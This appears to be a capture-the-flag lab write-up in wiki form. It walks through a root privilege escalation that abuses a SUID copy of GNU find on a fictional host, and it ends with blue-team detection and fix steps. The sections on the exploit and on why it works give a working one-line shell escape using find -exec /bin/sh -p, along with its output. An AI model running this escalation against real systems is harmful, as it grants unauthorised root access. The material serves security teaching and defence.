# C01 · Station A — GTFOBins SUID find · ★☆☆☆

> **Chapter:** [[Chapter-01-Overview]] · **Next:** [[C01-Station-B-GTFOBins-python]]
> **Host:** `hollow-fileproc-01` · **Target binary:** `/usr/local/bin/suid-find` (SUID root)
> **In one line:** `find` has `-exec` — it runs any command as whatever launched it. Make the launcher root (SUID), run `find -exec /bin/sh -p`, get a root shell.

> **Jargon kit — skim this once:**
> - **SUID bit** (`-rws` in `ls -l`) — when this file runs, the process acts as the file's **owner** (root here), not the caller (you).
> - **EUID / effective UID** — the identity the kernel checks for file access. The SUID bit sets EUID to the file's owner.
> - **`find -exec CMD \;`** — for each file `find` matches, run `CMD`. `find` is a general-purpose runner, not just a search tool.
> - **GTFOBins** — the canonical catalogue at [gtfobins.github.io](https://gtfobins.github.io/) of system binaries with documented shell escapes when they have extra privileges (SUID or sudo).

The easiest SUID bug in the whole lab. If you only remember one exploit from Chapter 01, make it this one — because dozens of tools (`find`, `awk`, `less`, `vim`, `nano`, `env`, `man`, `sed`, `perl`, `python3`, `tar`, `unzip`) have the same shape and the same GTFOBins recipe.

---

## 1. Mission brief

Hollow Industries' `hollow-fileproc-01` is their file-processing jump box. An ops engineer set up a SUID `find` months ago "to help the team clean old logs" and nobody reverted it. If you can spot the SUID bit on a tool it shouldn't be on, you own the box.

---

## 2. Recon

### 2.1 Find the SUID binaries

```bash
labuser1@target-suid:~$ find / -perm -4000 -type f 2>/dev/null
/usr/local/bin/suid-find           # ← Station A — a SUID copy of find
/usr/local/bin/suid-python
/usr/local/bin/logstats
/usr/local/bin/logreader
/usr/local/bin/report
/usr/bin/su
/usr/bin/sudo
/usr/bin/passwd
...
```

| Flag | Meaning |
|---|---|
| `-perm -4000` | "has at least the SUID bit set" (the leading `-` means "at least these bits") |
| `-type f` | regular files only |
| `2>/dev/null` | drop the "Permission denied" noise |

Nothing in `/usr/local/bin` ships that way on a stock Ubuntu. Every file there is custom — and the first one, `suid-find`, is Station A.

### 2.2 Confirm SUID + check it's really `find`

```bash
labuser1@target-suid:~$ ls -l /usr/local/bin/suid-find
-rwsr-xr-x 1 root root 448288 ... /usr/local/bin/suid-find
```

Read the mode left to right:

| Chars | Position | Meaning |
|:-:|---|---|
| `-` | file type | regular file |
| `rws` | owner (root) | read / write / execute — and the **`s`** is the SUID bit |
| `r-x` | group | read + execute |
| `r-x` | other (you) | read + execute |

Mode `4755`. Owner `root`. Confirm it really is `find`:

```bash
labuser1@target-suid:~$ /usr/local/bin/suid-find --version | head -1
find (GNU findutils) 4.9.0
```

Same binary as `/usr/bin/find` — the Dockerfile just did `cp` + `chmod 4755`. Under the hood, it has every flag `find` has, including `-exec`.

---

## 3. The flaw

**`/usr/local/bin/suid-find` runs as root because of the SUID bit, and `find` has `-exec` — a flag that runs any command you supply. Root + run-any-command = root shell.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You run</b><br/>suid-find . -maxdepth 0<br/>-exec /bin/sh -p \\;"] --> B["<b>kernel</b><br/>SUID bit raises<br/>EUID → 0"]
    B --> C["<b>find</b> (euid=0)<br/>matches '.' (one path)"]
    C --> D{"<b>-exec clause</b><br/>fires once per match"}
    D -->|"fork + execve<br/>as root"| E["<b>/bin/sh -p</b><br/>(-p keeps EUID = 0)"]
    E -->|"interactive"| F["<b>root shell</b><br/>cat /root/flag.txt"]
    style E fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style F fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

### The surprise, side-by-side

```bash
# BEFORE — use the REAL /usr/bin/find (no SUID). -exec runs as YOU.
labuser1@target-suid:~$ /usr/bin/find . -maxdepth 0 -exec id \;
uid=1001(labuser1) gid=1001(labuser1) groups=1001(labuser1)

# AFTER — use /usr/local/bin/suid-find (SUID). -exec runs as ROOT.
labuser1@target-suid:~$ /usr/local/bin/suid-find . -maxdepth 0 -exec id \;
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) groups=1001(labuser1)
```

Same `-exec id` both times. The only thing that changed is **which `find` launched it**. The SUID copy ran `id` with `euid=0`. If `-exec id` becomes `-exec /bin/sh -p`, you get an interactive root shell.

### Full exploit

**One line:**

```bash
labuser1@target-suid:~$ /usr/local/bin/suid-find . -maxdepth 0 -exec /bin/sh -p \; -quit
# sh-5.2# id
# uid=1001(labuser1) gid=1001(labuser1) euid=0(root) groups=1001(labuser1)
# sh-5.2# cat /root/flag.txt
# R2R{su1d_b1ts_are_forever_check_your_perms}
```

| Token | What it does |
|---|---|
| `/usr/local/bin/suid-find` | the SUID copy — **not** `/usr/bin/find` (that one is not SUID, no root) |
| `.` | starting path for the search. Any existing path works — we only need one match. |
| `-maxdepth 0` | match the starting path itself; don't actually walk anything |
| `-exec /bin/sh -p \;` | for the one "match", run `/bin/sh -p` |
| `-p` | tells `sh` to **keep the EUID** that SUID handed it. **Without `-p`**, `sh` resets EUID to the real UID (1001) on startup and you drop back to labuser1. |
| `\;` | **not `;`**. Escaped so your outer shell passes a literal `;` to `find` — that's how `find` knows where the `-exec` clause ends. Quoted (`';'`) works too. |
| `-quit` | exit `find` after the first `-exec` — tidier if you don't care about further matches |

---

## 5. Why it works

**One-line mechanic:** SUID makes the `find` process root. `find -exec` runs any command as the find process. So the command runs as root.

Three facts stack:

1. **SUID flips EUID.** On `execve` of a SUID file, the kernel sets EUID = file-owner's UID. `suid-find` is root-owned → process starts with EUID 0.
2. **`find -exec` is a general runner.** For each match, `find` forks and calls `execve` on the argv following `-exec` (terminated with `\;` or `\+`). The child inherits the parent's EUID — root.
3. **`-p` keeps the privilege.** Modern shells drop EUID back to real UID on startup if they don't match. `-p` ("privileged mode") disables that drop. No `-p` → you get a shell as labuser1; `-p` → shell stays root.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | `execve` of `/usr/local/bin/suid-find …` |
| 1 | kernel | SUID bit set → EUID = 0 for the new process |
| 2 | find (euid=0) | matches `.` (the one path with `-maxdepth 0`) |
| 3 | find | fork + `execve("/bin/sh", "-p")` as root |
| 4 | /bin/sh -p | starts; `-p` keeps EUID at 0 |
| 5 | you | root prompt, read the flag |

---

## 6. Pitfalls

1. **Forgetting `-p`.** `/bin/sh` or `/bin/bash` without `-p` resets EUID → real UID on startup. You'll get a shell — just as labuser1. **Always `-p`**.
2. **Using `;` instead of `\;`.** Your outer shell eats a bare `;` as a command separator before `find` sees it. You'll get `find: missing argument to -exec`. Escape (`\;`) or quote (`';'`).
3. **Running `/usr/bin/find` by mistake.** The system `find` is **not** SUID. `-exec id \;` would show `uid=1001`. Always use the full path to the SUID copy.
4. **`LD_PRELOAD` won't help here.** Common first-attempt trap. The loader sets `AT_SECURE=1` for SUID binaries and strips `LD_PRELOAD`/`LD_LIBRARY_PATH` from the environment. The library-side attack is a separate station: [[C01-Station-E-Shared-Object-Hijack]].

---

## 7. Blue team: detect

**Audit: SUID binaries that shouldn't exist.** Nothing in `/usr/local/bin`, `/opt`, or `/home` should carry the SUID bit on a stock Ubuntu — system tools live under `/usr/bin` and `/usr/sbin`.

```bash
find /usr/local /opt /home -perm -4000 -type f 2>/dev/null
```

Diff against a known-good baseline from your gold image. Every hit is a finding.

**Audit: SUID binaries whose name matches a GTFOBins candidate.**

```bash
for b in $(find / -perm -4000 -type f 2>/dev/null); do
  case "$(basename "$b")" in
    find|awk|less|more|vim|nano|env|man|sed|perl|python*|tar|unzip|ruby|gdb)
      echo "SUSPECT SUID (GTFOBins candidate): $b" ;;
  esac
done
```

Any hit is almost certainly a privesc — these tools have documented SUID shell escapes on [gtfobins.github.io](https://gtfobins.github.io/).

**Runtime (auditd):** catch a SUID binary spawning `/bin/sh` from a user session.

```
-a always,exit -F arch=b64 -S execve -F exe=/bin/sh -F euid=0 -F auid>=1000 -k root_sh_from_user
```

- `euid=0` → the process is root.
- `auid>=1000` → but the **login UID** is a real user (not a system daemon). `auid` is the loginuid, pinned by the kernel at login and surviving `setuid()`, so we can still tell a human session is behind it even after SUID flips the EUID.

---

## 8. Blue team: fix

**Immediate — strip the SUID bit, or delete the duplicate entirely:**

```bash
# Option 1: strip SUID in place. 4755 -> 0755.
chmod 0755 /usr/local/bin/suid-find
ls -l /usr/local/bin/suid-find
# -rwxr-xr-x 1 root root ... /usr/local/bin/suid-find     (the 's' is gone)
```

```bash
# Option 2 (recommended): just remove it. /usr/bin/find already exists.
rm /usr/local/bin/suid-find
```

**Structural:**

- **Never give SUID to a general-purpose tool.** `find`, `awk`, `vim`, `less`, `nano`, `env`, `man`, `sed`, `perl`, `python3`, `tar`, `unzip`, `ruby`, `gdb` all have GTFOBins "SUID" recipes — a SUID bit on any of them is `sudo bash` with extra steps.
- **Mount user-writable filesystems `nosuid`** (`/home`, `/tmp`, `/dev/shm`). Any SUID binary planted there is inert.
- **Keep a golden SUID inventory** from image build. Anything new at runtime is paged. One `find / -perm -4000 -type f` + diff kills this class of bug.

---

## 9. What you learned

- **SUID on a general-purpose tool is SUID on `/bin/bash`.** `find -exec`, `awk BEGIN{system()}`, `less !shell`, `vim :shell`, `python3 -c`, `perl -e` — same shape every time. Bookmark [GTFOBins](https://gtfobins.github.io/) and look up the binary name instead of memorising recipes.
- **`-p` is non-negotiable.** Every SUID shell escape you ever write — put `-p` on the `sh`/`bash` invocation.
- **The defender's one question:** *is this SUID really needed?* If yes, is it a tiny wrapper that does one thing, or a general-purpose tool that can run any argv? Shrink trust; strip SUID; mount `nosuid`.
- **This mirrors [[C03-Station-A-GTFOBins-sudo-find]].** Same tool (`find`), same `-exec`, same GTFOBins entry — the privilege just comes from `sudo` instead of the SUID bit. One idea, two triggers.
- **GTFOBins is the first thing to check on any box.** Every tool in `sudo -l` and every SUID file on disk goes through the GTFOBins lookup before anything else. The site tells you the exact one-line exploit for each.

---

> Next: [[C01-Station-B-GTFOBins-python]] — if the SUID binary is a scripting interpreter, you don't even need a GTFOBins "trick" — you can write any code you like.
> Related: [[C03-Station-A-GTFOBins-sudo-find]] · [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]]
